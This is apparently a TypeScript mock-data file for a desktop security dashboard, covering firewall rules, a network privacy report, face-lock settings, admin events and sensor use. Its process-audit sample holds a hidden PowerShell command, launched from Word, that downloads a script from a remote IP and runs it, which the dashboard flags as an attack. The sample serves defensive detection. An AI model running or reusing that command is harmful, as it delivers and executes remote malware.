          { id: "signed", label: "Allow downloaded signed apps", value: "Automatically", level: "info", hint: "Any signed app you download can accept incoming connections without asking.", fixable: false },
        ],
        rules: [
          rule("/Users/me/Downloads/helper", "allow", [{ level: "risk", message: "Runs from a temporary, shared or downloads folder, yet may accept connections from other machines." }, { level: "warn", message: "Not code-signed: nobody vouches for this program, and it may accept incoming connections." }]),
          rule("/Applications/OldTool.app", "allow", [{ level: "warn", message: "The program is no longer on disk; this rule is left over and can be removed." }]),
          rule("/opt/homebrew/bin/node", "allow", [{ level: "info", message: "Signed without a developer identity (normal for local builds and Homebrew tools)." }]),
          rule("/Applications/Docker.app", "allow"),
          rule("/Applications/Torrent.app", "block"),
          rule("/usr/libexec/sharingd", "allow", [], "system"),
        ],
      } as T;
    }
    case "add_firewall_rule":
    case "remove_firewall_rule":
    case "fix_firewall_setting":
      return undefined as T;
    case "start_site_watch":
    case "stop_site_watch":
      return undefined as T;
    case "audit_processes":
      return processAuditMock() as T;
    case "reset_sensor_access":
    case "open_privacy_pane":
      return undefined as T;
    default:
      throw new Error(`mock: unknown command ${command}`);
  }
}

function privacyReport(seconds: number): PrivacyReport {
  const dns = [["www.google.com", 14], ["api.github.com", 9], ["news.example.org", 7], ["cdn.shopify.com", 5], ["mail.provider.net", 4], ["telemetry.vendor.io", 3]] as const;
  return {
    supported: true,
    platform: "windows",
    tool: "pktmon",
    interface: null,
    durationSecs: seconds,
    capturedAtMs: Date.now(),
    totalPackets: 18342,
    totalBytes: 21_480_221,
    plaintextDnsQueries: 42,
    tlsHandshakes: 31,
    quicPackets: 5120,
    dotPackets: 0,
    visibleDomains: 9,
    dnsQueries: dns.map(([name, count]) => ({ name, count })),
    tlsNames: [
      { name: "www.google.com", count: 8, ech: false },
      { name: "api.github.com", count: 6, ech: false },
      { name: "news.example.org", count: 4, ech: false },
      { name: "cloudflare-ech.com", count: 3, ech: true },
    ],
    resolvers: [
      { address: "192.168.1.1", queries: 30, kind: "local", label: null },
      { address: "81.20.30.40", queries: 12, kind: "other", label: null },
    ],
    destinations: [
      { address: "142.250.74.14", name: "www.google.com", bytes: 12_900_000, packets: 9120, quic: true },
      { address: "140.82.121.6", name: "api.github.com", bytes: 3_200_000, packets: 2210, quic: false },
      { address: "151.101.1.69", name: null, bytes: 1_100_000, packets: 880, quic: false },
    ],
    encryptedDnsProviders: [],
    findings: [
      { level: "high", title: "42 DNS lookups were sent unencrypted", detail: "Every site and service name your devices looked up can be read by your ISP, and by anyone on your Wi-Fi or network path. DNS isn't covered by HTTPS.", remediation: "Settings > Network & internet > your connection > DNS server assignment > Manual, then set a provider (for example 1.1.1.1) and choose \"Encrypted only (DNS over HTTPS)\"." },
      { level: "info", title: "DNS goes through your router", detail: "Lookups are sent to 192.168.1.1 on your local network. Routers normally forward them to your ISP's resolver.", remediation: null },
      { level: "medium", title: "3 site names are readable in HTTPS handshakes", detail: "Even with encrypted DNS, the first message of a normal HTTPS connection carries the site name (SNI) in plaintext.", remediation: "A VPN or Tor hides these from the ISP (the VPN provider sees them instead)." },
      { level: "good", title: "Some connections hide the site name (ECH)", detail: "These use Encrypted Client Hello, so only the provider's generic name is visible.", remediation: null },
    ],
    error: null,
  };
}

// FaceLock demo: one false lock to review, one stranger, a second model that isn't usable yet.
const faceLockDemo = {
  paused: false,
  people: [{ name: "Owner", samples: { sface: 75, adaface: 0 } as Record<string, number>, crops: 0 }],
  events: [
    { id: "20261119-091502-120", time: Date.now() / 1000 - 3 * 3600, kind: "clear", score: 0.24, model: "sface", signin_after: 6, label: null as string | null, has_photo: false, can_teach: true },
    { id: "20261118-174011-480", time: Date.now() / 1000 - 19 * 3600, kind: "unclear", score: null, model: "sface", signin_after: 240, label: null as string | null, has_photo: false, can_teach: false },
    { id: "20261117-120344-015", time: Date.now() / 1000 - 47 * 3600, kind: "clear", score: 0.08, model: "sface", signin_after: 1800, label: "stranger" as string | null, has_photo: false, can_teach: true },
  ],
  settings: { threshold: 0.3, keep_lock_photos: true, photo_days: 7, camera: 0 } as Record<string, number | boolean>,
  detectionRules: {
    threshold: 0.3, min_face_width: 90, check_interval_sec: 0.3, strikes_to_lock: 2, unclear_strikes_to_lock: 10,
    lock_on_clear_face: true, lock_on_unverified_face: true,
  },
};

function faceLockMock([command, target, value, extra]: string[]) {
  const d = faceLockDemo;
  const event = d.events.find((e) => e.id === target);
  switch (command) {
    case "status":
      return {
        ok: true, version: 4, home: "C:\\Users\\demo\\FaceLock", running: true, state: d.paused ? "paused" : "watching", paused: d.paused,
        model: "sface", threshold: d.settings.threshold, camera: d.settings.camera, keep_lock_photos: d.settings.keep_lock_photos, photo_days: d.settings.photo_days,
        strikes_to_lock: d.detectionRules.strikes_to_lock, detection_rules: { ...d.detectionRules, threshold: d.settings.threshold },
        people: d.people,
        models: [
          { id: "sface", builtin: true, path: "", exists: true, threshold: d.settings.threshold, dim: null, active: true, samples: d.people.reduce((n, p) => n + (p.samples.sface ?? 0), 0) },
          { id: "adaface", builtin: false, path: "C:\\Users\\demo\\FaceLock\\models\\adaface_ir101.onnx", exists: true, threshold: 0.3, dim: 512, active: false, samples: 0 },
        ],
        locks: { day: 1, week: d.events.length, false_week: d.events.filter((e) => (e.label ? e.label !== "stranger" : e.signin_after <= 30)).length, to_review: d.events.filter((e) => !e.label).length },
        score: { checks: 5210, typical: 0.612, lowest: 0.24 },
        hours: Array.from({ length: 30 }, (_, i) => ({ hour: String(i), checks: 200, average: 0.55 + 0.1 * Math.sin(i / 3), lowest: 0.3 })),
      };
    case "events":
      return { ok: true, events: d.events };
    case "evaluate":
      return { ok: true, models: [{ id: "sface", threshold: d.settings.threshold, samples: 75, strangers: 1, suggested: null, you: { median: 0.914, worst5: 0.658, rejected: 0 }, others: { median: 0.08, highest5: 0.08, accepted: 0 } }] };
    case "label":
      if (event) event.label = value === "--stranger" ? "stranger" : extra;
      return { ok: true };
    case "enroll": {
      const person = d.people.find((p) => p.name === value);
      if (person) person.samples.sface += 25;
      else d.people.push({ name: value, samples: { sface: 25, adaface: 25 }, crops: 25 });
      return { ok: true };
    }
    case "person-remove":
      if (d.people.length === 1) throw new Error("That would leave nobody FaceLock recognises, so it would lock everyone. Add another person first, or pause FaceLock.");
      d.people = d.people.filter((p) => p.name !== target);
      return { ok: true };
    case "person-rename":
      d.people = d.people.map((p) => (p.name === target ? { ...p, name: value } : p));
      return { ok: true };
    case "cameras":
      return { ok: true, cameras: [{ index: 0, size: "640x480" }, { index: 1, size: "1280x720" }] };
    case "model-use":
      throw new Error("Only 0 face samples exist for adaface; FaceLock would lock everyone. Add samples for it first (Add samples captures them for every model).");
    case "set":
      d.settings[target] = target === "keep_lock_photos" ? value === "true" : Number(value);
      return { ok: true };
    case "save-rules": {
      const { rules } = JSON.parse(target);
      d.detectionRules = rules;
      d.settings.threshold = rules.threshold;
      return { ok: true, detection_rules: rules };
    }
    case "pause":
    case "resume":
      d.paused = command === "pause";
      return { ok: true };
    default:
      return { ok: true };
  }
}

function processAuditMock() {
  const now = Date.now();
  return {
    supported: true,
    scannedAtMs: now,
    durationMs: 1840,
    processCount: 412,
    views: [
      { name: "System list", detail: "NtQuerySystemInformation", count: 412 },
      { name: "Toolhelp32", detail: "CreateToolhelp32Snapshot", count: 412 },
      { name: "EnumProcesses", detail: "the PSAPI process list", count: 412 },
      { name: "Direct probe", detail: "OpenProcess on every possible process id", count: 413 },
    ],
    hidden: [
      {
        pid: 7316,
        name: "svch0st.exe",
        exePath: "C:\\ProgramData\\svch0st.exe",
        seenBy: [],
        missingFrom: ["System list", "Toolhelp32", "EnumProcesses"],
        severity: "high",
        message: "Answers when asked for directly, but every process listing leaves it out: the way rootkits hide a process",
      },
    ],
    findings: [
      {
        pid: 9120,
        parentPid: 4410,
        name: "powershell.exe",
        exePath: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        parentName: "WINWORD.EXE",
        commandLine: "powershell -nop -windowstyle hidden -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')",
        userId: null,
        cpuPercent: 2.1,
        startedMs: now - 600_000,
        signature: null,
        severity: "high",
        flags: [
          { code: "shell-from-document-app", severity: "high", message: "powershell.exe was started by WINWORD.EXE: a browser or document app opening a command shell is how many attacks begin" },
          { code: "download-and-run", severity: "high", message: "Downloads a PowerShell script and runs it in memory" },
          { code: "hidden-window", severity: "medium", message: "Runs PowerShell in a hidden window" },
        ],
      },
      {
        pid: 5532,
        parentPid: 1,
        name: "updater",
        exePath: "C:\\Users\\you\\AppData\\Local\\Temp\\updater.exe",
        parentName: "explorer.exe",
        commandLine: "updater.exe --silent",
        userId: null,
        cpuPercent: 96,
        startedMs: now - 3_600_000,
        signature: null,
        severity: "high",
        flags: [
          { code: "temp-folder", severity: "high", message: "Runs from a temporary or public folder, where malware drops its programs" },
          { code: "high-cpu", severity: "medium", message: "Uses 96% of a CPU core while also looking suspicious (miners do this)" },
        ],
      },
      {
        pid: 2210,
        parentPid: 1,
        name: "Code Helper",
        exePath: "C:\\Program Files\\Old\\helper.exe",
        parentName: null,
        commandLine: "",
        userId: null,
        cpuPercent: 0,
        startedMs: now - 86_400_000,
        signature: null,
        severity: "info",
        flags: [{ code: "deleted-executable", severity: "info", message: "Running an older copy whose file was replaced, usually by an update. Restart it to use the new version" }],
      },
    ],
    systemFlags: [],
    error: null,
  };
}

function adminAccessMock(hours: number) {
  const now = Date.now();
  const min = 60_000;
  const ev = (minutesAgo: number, e: Record<string, unknown>) => ({
    atMs: now - minutesAgo * min,
    success: true,
    severity: "info",
    user: "alex",
    targetUser: null,
    app: null,
    appPath: null,
    command: null,
    remoteAddress: null,
    raw: null,
    ...e,
  });
  const events = [
    ev(4, { kind: "prompt", title: "Administrator password entered", detail: "Install software", app: "Installer", appPath: "/System/Library/CoreServices/Installer.app/Contents/MacOS/Installer", raw: "system.install.software" }),
    ev(38, { kind: "sudo", title: "Command run as root", detail: "/usr/sbin/softwareupdate --install --all", targetUser: "root", command: "/usr/sbin/softwareupdate --install --all", app: "Terminal (ttys003)" }),
    ev(95, { kind: "no-prompt", severity: "medium", title: "Admin right used without a password prompt", detail: "Run a program with administrator privileges", user: null, app: "CleanMyDisk Helper", appPath: "/Applications/CleanMyDisk.app/Contents/MacOS/CleanMyDisk Helper", raw: "system.privilege.admin" }),
    ev(180, { kind: "prompt", success: false, severity: "medium", title: "Wrong administrator password", detail: "Change Privacy & Security settings", app: "System Settings", raw: "system.preferences.security" }),
    ev(181, { kind: "prompt", title: "Administrator password entered", detail: "Change Privacy & Security settings", app: "System Settings", raw: "system.preferences.security" }),
    ev(60 * 7, { kind: "remote-login", severity: "medium", title: "Remote sign-in (SSH)", detail: "Signed in with publickey", remoteAddress: "192.168.1.24" }),
    ev(60 * 9, { kind: "remote-login", success: false, severity: "medium", title: "Failed remote sign-in (SSH)", detail: "Wrong password", user: "admin", remoteAddress: "203.0.113.9" }),
    ev(60 * 20, { kind: "su", severity: "medium", title: "Switched to root", detail: "su on /dev/ttys001", targetUser: "root" }),
    ev(60 * 30, { kind: "prompt", title: "Administrator password entered", detail: "Install or change a background system service", app: "Docker", appPath: "/Applications/Docker.app/Contents/MacOS/Docker", raw: "com.apple.ServiceManagement.daemons.modify" }),
    ev(60 * 50, { kind: "prompt", title: "Administrator password entered", detail: "Allow developer tools to inspect other apps", app: "DevToolsSecurity", raw: "config.modify.system.privilege.taskport.debug" }),
  ].filter((e) => e.atMs >= now - hours * 3_600_000);
  return { supported: true, platform: "macos", events, historySinceMs: now - Math.min(hours, 72) * 3_600_000, error: null };
}

function sensorMock() {
  const now = Date.now();
  const app = (bundleId: string, name: string) => ({ bundleId, name, path: `/Applications/${name}.app`, system: false });
  const zoom = app("us.zoom.xos", "zoom.us");
  const chrome = app("com.google.Chrome", "Google Chrome");
  const slack = app("com.tinyspeck.slackmacgap", "Slack");
  return {
    supported: true,
    active: [{ kind: "microphone", app: zoom, startMs: now - 12 * 60_000, endMs: null }],
    sessions: [
      { kind: "microphone", app: zoom, startMs: now - 12 * 60_000, endMs: null },
      { kind: "camera", app: zoom, startMs: now - 12 * 60_000, endMs: now - 2 * 60_000 },
      { kind: "camera", app: chrome, startMs: now - 3 * 3_600_000, endMs: now - 3 * 3_600_000 + 25 * 60_000 },
      { kind: "screen", app: slack, startMs: now - 5 * 3_600_000, endMs: now - 5 * 3_600_000 + 8 * 60_000 },
    ],
    historySinceMs: now - 24 * 3_600_000,
    grants: [
      { kind: "camera", app: zoom, access: "allowed", changedMs: now - 40 * 86_400_000 },
      { kind: "microphone", app: zoom, access: "allowed", changedMs: now - 40 * 86_400_000 },
      { kind: "camera", app: chrome, access: "allowed", changedMs: now - 200 * 86_400_000 },
      { kind: "microphone", app: slack, access: "denied", changedMs: now - 10 * 86_400_000 },
      { kind: "screen", app: slack, access: "allowed", changedMs: now - 10 * 86_400_000 },
    ],
    grantsError: null,
    error: null,
  };
}
